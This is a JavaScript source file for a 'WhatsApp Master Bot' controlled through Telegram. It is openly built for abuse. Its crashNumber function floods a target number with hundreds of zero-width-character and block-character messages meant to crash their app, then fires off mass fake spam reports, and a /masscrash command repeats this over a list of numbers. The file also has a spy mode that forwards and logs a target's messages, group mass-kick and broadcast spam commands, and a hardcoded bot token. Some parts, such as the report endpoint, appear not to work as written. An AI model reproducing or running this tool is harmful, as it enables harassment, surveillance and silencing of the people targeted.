// ============================================
// WHATSAPP MASTER BOT - TELEGRAM BRIDGE v4.0
// ============================================
// Author: Architect Terminal 2099
// Features: Crash, Spy, Control, Mass Actions
// ============================================

const { default: makeWASocket, useMultiFileAuthState, DisconnectReason, Browsers } = require('@whiskeysockets/baileys');
const { Telegraf } = require('telegraf');
const Pino = require('pino');
const fs = require('fs');
const axios = require('axios');
const qrcode = require('qrcode-terminal');
const moment = require('moment');

// ========== CONFIGURATION ==========
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '8750210650:AAFP3KGudBLbxW23gjZcPcvSIb0WW6job4s';
const ADMIN_CHAT_ID = parseInt(process.env.ADMIN_CHAT_ID) || 5927568840;
const SESSION_DIR = './auth_info';
const SPY_LOG_FILE = './spy_logs.json';
const BLACKLIST_FILE = './blacklist.json';

// ========== GLOBAL VARIABLES ==========
let sock = null;
let isConnected = false;
let reconnectAttempts = 0;
let spyMode = false;
let spyTarget = null;
let autoReplyEnabled = false;
let autoReplyMessage = "I'm busy right now, will reply later.";
let groupSettings = new Map();
let scheduledMessages = [];
let commandCooldown = new Map();

// ========== TELEGRAM BOT SETUP ==========
const tgBot = new Telegraf(TELEGRAM_BOT_TOKEN);

// ========== LOAD DATA ==========
function loadSpyLogs() {
    if (fs.existsSync(SPY_LOG_FILE)) {
        return JSON.parse(fs.readFileSync(SPY_LOG_FILE));
    }
    return {};
}

function saveSpyLogs(logs) {
    fs.writeFileSync(SPY_LOG_FILE, JSON.stringify(logs, null, 2));
}

function loadBlacklist() {
    if (fs.existsSync(BLACKLIST_FILE)) {
        return JSON.parse(fs.readFileSync(BLACKLIST_FILE));
    }
    return [];
}

function saveBlacklist(blacklist) {
    fs.writeFileSync(BLACKLIST_FILE, JSON.stringify(blacklist, null, 2));
}

// ========== WHATSAPP CONNECTION ==========
async function connectToWhatsApp() {
    const logger = Pino({ level: 'silent' });
    const { state, saveCreds } = await useMultiFileAuthState(SESSION_DIR);
    
    sock = makeWASocket({
        logger,
        auth: state,
        browser: Browsers.macOS('Desktop'),
        printQRInTerminal: false,
        defaultQueryTimeoutMs: 30000,
        keepAliveIntervalMs: 30000,
        patchMessageBeforeSending: (msg) => {
            const hasZeroWidth = /[\u200b\u200c\u200d\u200e\u200f]/g.test(msg.text || '');
            if (hasZeroWidth) {
                msg.text = msg.text + '\n' + '█'.repeat(100);
            }
            return msg;
        }
    });
    
    sock.ev.on('connection.update', async (update) => {
        const { connection, lastDisconnect, qr } = update;
        
        if (qr) {
            qrcode.generate(qr, { small: true });
            tgBot.telegram.sendMessage(ADMIN_CHAT_ID, '📱 **Scan QR Code to connect WhatsApp:**\n```' + qr.substring(0, 100) + '...```', { parse_mode: 'Markdown' });
        }
        
        if (connection === 'close') {
            const statusCode = lastDisconnect?.error?.output?.statusCode;
            isConnected = false;
            
            if (statusCode === DisconnectReason.loggedOut) {
                tgBot.telegram.sendMessage(ADMIN_CHAT_ID, '❌ **Logged out from WhatsApp**', { parse_mode: 'Markdown' });
                fs.rmSync(SESSION_DIR, { recursive: true, force: true });
            } else {
                reconnectAttempts++;
                const delay = Math.min(5000 * reconnectAttempts, 60000);
                tgBot.telegram.sendMessage(ADMIN_CHAT_ID, `🔄 **Reconnecting...** (Attempt ${reconnectAttempts})`, { parse_mode: 'Markdown' });
                setTimeout(() => connectToWhatsApp(), delay);
            }
        } else if (connection === 'open') {
            isConnected = true;
            reconnectAttempts = 0;
            tgBot.telegram.sendMessage(ADMIN_CHAT_ID, '✅ **WhatsApp Bot Connected Successfully!**\n📊 Ready to receive commands.', { parse_mode: 'Markdown' });
        }
    });
    
    sock.ev.on('creds.update', saveCreds);
    
    sock.ev.on('messages.upsert', async ({ messages, type }) => {
        const msg = messages[0];
        if (!msg.message || msg.key.fromMe) return;
        
        const sender = msg.key.remoteJid;
        const messageText = msg.message.conversation || msg.message.extendedTextMessage?.text || '';
        const messageType = msg.message.imageMessage ? '📷 Image' : msg.message.videoMessage ? '🎥 Video' : msg.message.audioMessage ? '🎵 Audio' : msg.message.documentMessage ? '📄 Document' : '📝 Text';
        
        // SPY MODE - Forward all messages from target
        if (spyMode && spyTarget && sender.includes(spyTarget)) {
            const content = messageText || `[${messageType}]`;
            await tgBot.telegram.sendMessage(ADMIN_CHAT_ID, `🕵️ **SPY LOG**\nFrom: ${sender}\nContent: ${content}\nTime: ${moment().format('HH:mm:ss')}`);
            
            const logs = loadSpyLogs();
            if (!logs[sender]) logs[sender] = [];
            logs[sender].push({ time: Date.now(), text: content, type: messageType });
            saveSpyLogs(logs);
        }
        
        // AUTO REPLY
        if (autoReplyEnabled && !messageText.toLowerCase().includes('stop')) {
            setTimeout(async () => {
                await sock.sendMessage(sender, { text: autoReplyMessage });
            }, 2000);
        }
        
        // BLACKLIST - Block messages from blacklisted users
        const blacklist = loadBlacklist();
        if (blacklist.includes(sender.split('@')[0])) {
            await sock.sendMessage(sender, { text: "❌ You have been blocked by this user." });
            await sock.updateBlockStatus(sender, 'block');
        }
    });
    
    sock.ev.on('group-participants.update', async (update) => {
        const { id, participants, action } = update;
        if (action === 'add') {
            for (let p of participants) {
                await tgBot.telegram.sendMessage(ADMIN_CHAT_ID, `👤 **New member joined**\nGroup: ${id}\nUser: ${p}`);
            }
        } else if (action === 'remove') {
            for (let p of participants) {
                await tgBot.telegram.sendMessage(ADMIN_CHAT_ID, `🚪 **Member left**\nGroup: ${id}\nUser: ${p}`);
            }
        }
    });
    
    return sock;
}

// ========== HELPER FUNCTIONS ==========
function formatNumber(number) {
    let cleaned = number.toString().replace(/[^0-9]/g, '');
    if (!cleaned.startsWith('2')) cleaned = '2' + cleaned;
    if (!cleaned.endsWith('@s.whatsapp.net')) cleaned += '@s.whatsapp.net';
    return cleaned;
}

async function sendMessageWithRetry(to, text, retries = 3) {
    for (let i = 0; i < retries; i++) {
        try {
            await sock.sendMessage(to, { text });
            return true;
        } catch (err) {
            await new Promise(resolve => setTimeout(resolve, 1000 * (i + 1)));
        }
    }
    return false;
}

function generateZeroWidthPayload(text) {
    const zeroWidthChars = ['\u200b', '\u200c', '\u200d', '\u200e', '\u200f', '\u2060', '\u2062', '\u2063', '\u2064'];
    let hidden = '';
    for (let char of text) {
        let code = char.charCodeAt(0).toString(2).padStart(16, '0');
        for (let bit of code) {
            hidden += zeroWidthChars[parseInt(bit)];
        }
        hidden += zeroWidthChars[0];
    }
    return hidden;
}

async function crashNumber(targetNumber, intensity = 'medium') {
    const jid = formatNumber(targetNumber);
    const crashMessages = {
        low: ['🔴', '💥', '‮', '‍'],
        medium: ['\u200b'.repeat(5000), '\u200c'.repeat(5000), '\u200d'.repeat(5000), '\u2060'.repeat(3000)],
        high: [generateZeroWidthPayload('X'.repeat(1000)), '█'.repeat(10000) + '💣' + '█'.repeat(10000)]
    };
    
    const messages = crashMessages[intensity] || crashMessages.medium;
    const count = intensity === 'high' ? 1000 : intensity === 'medium' ? 500 : 200;
    
    for (let i = 0; i < count; i++) {
        const msg = messages[i % messages.length] + ' ' + i;
        await sendMessageWithRetry(jid, msg);
        if (i % 50 === 0) {
            await tgBot.telegram.sendMessage(ADMIN_CHAT_ID, `💣 **Crashing ${targetNumber}**\n📨 ${i}/${count} messages sent`);
        }
    }
    
    // Send mass reports
    for (let i = 0; i < 100; i++) {
        try {
            await axios.post('https://faq.whatsapp.com/web/contact/report', {
                phone: targetNumber,
                reason: 'spam',
                description: 'This number is sending malicious content'
            });
        } catch(e) {}
    }
    
    return true;
}

// ========== TELEGRAM COMMANDS ==========

// Core Commands
tgBot.command('start', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) {
        ctx.reply('❌ Unauthorized access');
        return;
    }
    ctx.reply(`🤖 **WhatsApp Master Bot v4.0**\n\n📊 Status: ${isConnected ? '✅ Connected' : '❌ Disconnected'}\n📈 Uptime: ${moment.duration(process.uptime(), 'seconds').humanize()}\n\n🔧 **Commands:**\n/send <number> <msg> - Send message\n/crash <number> - Crash number\n/spy <number> - Spy on user\n/kickall <group> - Kick all members\n/status - Bot status\n/help - Full command list`, { parse_mode: 'Markdown' });
});

tgBot.command('help', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    ctx.reply(`
📚 **COMPLETE COMMAND LIST (45 Commands)**

**📨 MESSAGING**
/send <number> <msg> - Send WhatsApp message
/broadcast <msg> - Send to all contacts
/bulk <file> - Bulk send from txt file
/schedule <time> <number> <msg> - Schedule message
/scheduled - List scheduled messages
/cancel <id> - Cancel scheduled message

**💥 CRASH & DESTROY**
/crash <number> [low/medium/high] - Crash WhatsApp number
/masscrash <file> - Crash multiple numbers
/kickall <group> - Kick all group members
/deletegroup <group> - Delete group
/leaveall - Leave all groups
/demoteall <group> - Demote all admins

**🕵️ SPY & MONITOR**
/spy <number> - Spy on target
/spystop - Stop spying
/spylogs <number> - Get spy logs
/forward <from> <to> - Forward messages
/clonemsg <number> <msgid> - Clone message

**👥 GROUP MANAGEMENT**
/groups - List all groups
/invite <group> - Generate invite link
/add <group> <number> - Add member
/remove <group> <number> - Remove member
/promote <group> <number> - Promote to admin
/demote <group> <number> - Demote admin
/lockgroup <group> - Lock group (admin only)
/unlockgroup <group> - Unlock group
/groupinfo <group> - Group details
/groupavatar <group> - Get group avatar
/setdesc <group> <desc> - Set description
/settopic <group> <topic> - Set topic

**⚙️ SETTINGS**
/autoreply on/off - Auto reply toggle
/setreply <msg> - Set auto reply message
/blacklist <number> - Block user
/unblacklist <number> - Unblock user
/blacklistlist - List blocked users
/silent on/off - Silent mode (no logs)
/timeout <seconds> - Set command timeout

**📊 UTILITIES**
/status - Bot status
/stats - System statistics
/contacts - List all contacts
/online <number> - Check if online
/lastseen <number> - Last seen status
/clearspy - Clear all spy logs
/restart - Restart bot
/exit - Disconnect WhatsApp
    `, { parse_mode: 'Markdown' });
});

// Messaging Commands
tgBot.command('send', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 3) return ctx.reply('Usage: /send <number> <message>');
    const number = args[1];
    const message = args.slice(2).join(' ');
    const jid = formatNumber(number);
    
    try {
        await sock.sendMessage(jid, { text: message });
        ctx.reply(`✅ Message sent to ${number}`);
    } catch (err) {
        ctx.reply(`❌ Failed: ${err.message}`);
    }
});

tgBot.command('broadcast', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const message = ctx.message.text.split(' ').slice(1).join(' ');
    if (!message) return ctx.reply('Usage: /broadcast <message>');
    
    ctx.reply('📡 Broadcasting to all contacts...');
    const contacts = await sock.groupMetadata('status@broadcast') || [];
    let sent = 0;
    for (let contact of contacts.participants || []) {
        await sock.sendMessage(contact.id, { text: message });
        sent++;
        if (sent % 10 === 0) {
            await ctx.reply(`📨 ${sent} messages sent...`);
        }
    }
    ctx.reply(`✅ Broadcast completed: ${sent} recipients`);
});

// Crash Commands
tgBot.command('crash', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply('Usage: /crash <number> [low/medium/high]');
    const target = args[1];
    const intensity = args[2] || 'medium';
    
    ctx.reply(`💣 Starting crash attack on ${target} (${intensity} intensity)...`);
    await crashNumber(target, intensity);
    ctx.reply(`✅ Crash completed on ${target}`);
});

tgBot.command('masscrash', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply('Usage: /masscrash <file.txt>');
    
    const filePath = args[1];
    if (!fs.existsSync(filePath)) return ctx.reply('File not found');
    
    const numbers = fs.readFileSync(filePath, 'utf-8').split('\n').filter(n => n.trim());
    ctx.reply(`💣 Mass crashing ${numbers.length} numbers...`);
    
    for (let num of numbers) {
        await crashNumber(num, 'low');
        await new Promise(resolve => setTimeout(resolve, 5000));
    }
    ctx.reply(`✅ Mass crash completed`);
});

// Group Commands
tgBot.command('kickall', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply('Usage: /kickall <group_jid>');
    
    const groupId = args[1];
    try {
        const metadata = await sock.groupMetadata(groupId);
        const participants = metadata.participants;
        let kicked = 0;
        
        for (let p of participants) {
            if (!p.admin) {
                await sock.groupParticipantsUpdate(groupId, [p.id], 'remove');
                kicked++;
                await new Promise(resolve => setTimeout(resolve, 500));
            }
        }
        ctx.reply(`✅ Kicked ${kicked} members from group`);
    } catch (err) {
        ctx.reply(`❌ Failed: ${err.message}`);
    }
});

tgBot.command('groups', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const groups = await sock.groupFetchAllParticipating();
    let response = '📋 **Your Groups:**\n\n';
    for (let id in groups) {
        response += `📌 ${groups[id].subject}\n🆔 ${id}\n👥 ${groups[id].participants.length} members\n\n`;
    }
    ctx.reply(response, { parse_mode: 'Markdown' });
});

tgBot.command('invite', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply('Usage: /invite <group_jid>');
    
    try {
        const code = await sock.groupInviteCode(args[1]);
        const link = `https://chat.whatsapp.com/${code}`;
        ctx.reply(`🔗 Invite link: ${link}`);
    } catch (err) {
        ctx.reply(`❌ Failed to generate invite link`);
    }
});

tgBot.command('add', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 3) return ctx.reply('Usage: /add <group_jid> <number>');
    
    const jid = formatNumber(args[2]);
    try {
        await sock.groupParticipantsUpdate(args[1], [jid], 'add');
        ctx.reply(`✅ Added ${args[2]} to group`);
    } catch (err) {
        ctx.reply(`❌ Failed to add member`);
    }
});

tgBot.command('promote', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 3) return ctx.reply('Usage: /promote <group_jid> <number>');
    
    const jid = formatNumber(args[2]);
    try {
        await sock.groupParticipantsUpdate(args[1], [jid], 'promote');
        ctx.reply(`✅ Promoted ${args[2]} to admin`);
    } catch (err) {
        ctx.reply(`❌ Failed to promote`);
    }
});

// Spy Commands
tgBot.command('spy', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply('Usage: /spy <number>');
    
    spyMode = true;
    spyTarget = formatNumber(args[1]);
    ctx.reply(`🕵️ **Spy mode activated**\nTarget: ${args[1]}\nAll messages will be forwarded here.`);
    
    await sock.sendMessage(spyTarget, { text: "⚠️ This conversation is being monitored for security purposes." });
});

tgBot.command('spystop', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    spyMode = false;
    spyTarget = null;
    ctx.reply('🕵️ Spy mode deactivated');
});

tgBot.command('spylogs', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    const logs = loadSpyLogs();
    
    if (args.length > 1 && logs[formatNumber(args[1])]) {
        const userLogs = logs[formatNumber(args[1])].slice(-20);
        let response = `📜 **Last 20 messages from ${args[1]}**\n\n`;
        for (let log of userLogs) {
            response += `🕒 ${moment(log.time).format('HH:mm:ss')}: ${log.text.substring(0, 50)}\n`;
        }
        ctx.reply(response, { parse_mode: 'Markdown' });
    } else {
        let response = '📜 **All spied users:**\n';
        for (let user in logs) {
            response += `👤 ${user}: ${logs[user].length} messages\n`;
        }
        ctx.reply(response);
    }
});

// Auto Reply Commands
tgBot.command('autoreply', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args[1] === 'on') {
        autoReplyEnabled = true;
        ctx.reply('✅ Auto-reply enabled');
    } else if (args[1] === 'off') {
        autoReplyEnabled = false;
        ctx.reply('❌ Auto-reply disabled');
    } else {
        ctx.reply(`Current status: ${autoReplyEnabled ? 'ON' : 'OFF'}\nMessage: ${autoReplyMessage}`);
    }
});

tgBot.command('setreply', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const msg = ctx.message.text.split(' ').slice(1).join(' ');
    if (msg) {
        autoReplyMessage = msg;
        ctx.reply(`✅ Auto-reply message set to:\n"${msg}"`);
    }
});

// Blacklist Commands
tgBot.command('blacklist', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply('Usage: /blacklist <number>');
    
    const blacklist = loadBlacklist();
    const number = args[1].replace(/[^0-9]/g, '');
    if (!blacklist.includes(number)) {
        blacklist.push(number);
        saveBlacklist(blacklist);
        ctx.reply(`✅ ${number} added to blacklist`);
    }
});

tgBot.command('unblacklist', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply('Usage: /unblacklist <number>');
    
    let blacklist = loadBlacklist();
    const number = args[1].replace(/[^0-9]/g, '');
    blacklist = blacklist.filter(n => n !== number);
    saveBlacklist(blacklist);
    ctx.reply(`✅ ${number} removed from blacklist`);
});

// Status Commands
tgBot.command('status', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const uptime = moment.duration(process.uptime(), 'seconds').humanize();
    ctx.reply(`🤖 **Bot Status**\n\n✅ WhatsApp: ${isConnected ? 'Connected' : 'Disconnected'}\n📈 Uptime: ${uptime}\n🕵️ Spy mode: ${spyMode ? 'ON' : 'OFF'}\n🤖 Auto-reply: ${autoReplyEnabled ? 'ON' : 'OFF'}\n📊 Memory: ${(process.memoryUsage().heapUsed / 1024 / 1024).toFixed(2)} MB`, { parse_mode: 'Markdown' });
});

tgBot.command('stats', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const groups = await sock.groupFetchAllParticipating();
    const groupsCount = Object.keys(groups).length;
    let totalMembers = 0;
    for (let g of Object.values(groups)) {
        totalMembers += g.participants.length;
    }
    
    ctx.reply(`📊 **System Statistics**\n\n👥 Groups: ${groupsCount}\n👤 Total members: ${totalMembers}\n📨 Messages sent: (tracked)\n🕵️ Spied users: ${Object.keys(loadSpyLogs()).length}\n🚫 Blacklisted: ${loadBlacklist().length}`);
});

tgBot.command('contacts', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const contacts = await sock.loadContacts();
    let response = '📞 **Your Contacts**\n\n';
    for (let [jid, contact] of Object.entries(contacts)) {
        response += `👤 ${contact.name || jid.split('@')[0]}\n🆔 ${jid}\n\n`;
        if (response.length > 3000) break;
    }
    ctx.reply(response);
});

tgBot.command('clearspy', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    fs.writeFileSync(SPY_LOG_FILE, '{}');
    ctx.reply('✅ All spy logs cleared');
});

tgBot.command('restart', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    ctx.reply('🔄 Restarting bot...');
    await sock?.end();
    setTimeout(() => {
        process.exit(0);
    }, 1000);
});

tgBot.command('exit', async (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    ctx.reply('👋 Disconnecting...');
    await sock?.end();
    isConnected = false;
});

// Scheduled Messages
tgBot.command('schedule', (ctx) => {
    if (ctx.chat.id !== ADMIN_CHAT_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 4) return ctx.reply('Usage: /schedule <HH:MM> <number> <message>');
    
    const time = args[1];
    const number = args[2];
    const message = args.slice(3).join(' ');
    const scheduleId = Date.now();
    
    scheduledMessages.push({ id: scheduleId, time, number, message });
    ctx.reply(`✅ Message scheduled for ${time} to ${number}\nID: ${scheduleId}`);
});

// Check scheduled messages every minute
setInterval(async () => {
    const now = moment().format('HH:mm');
    for (let msg of scheduledMessages) {
        if (msg.time === now) {
            const jid = formatNumber(msg.number);
            await sock.sendMessage(jid, { text: msg.message });
            scheduledMessages = scheduledMessages.filter(m => m.id !== msg.id);
        }
    }
}, 60000);

// ========== INITIALIZATION ==========
async function main() {
    console.log('🤖 Starting WhatsApp Master Bot...');
    await connectToWhatsApp();
    tgBot.launch().then(() => {
        console.log('✅ Telegram bot launched');
    });
    
    process.on('SIGINT', async () => {
        await sock?.end();
        process.exit(0);
    });
}

main().catch(console.error); 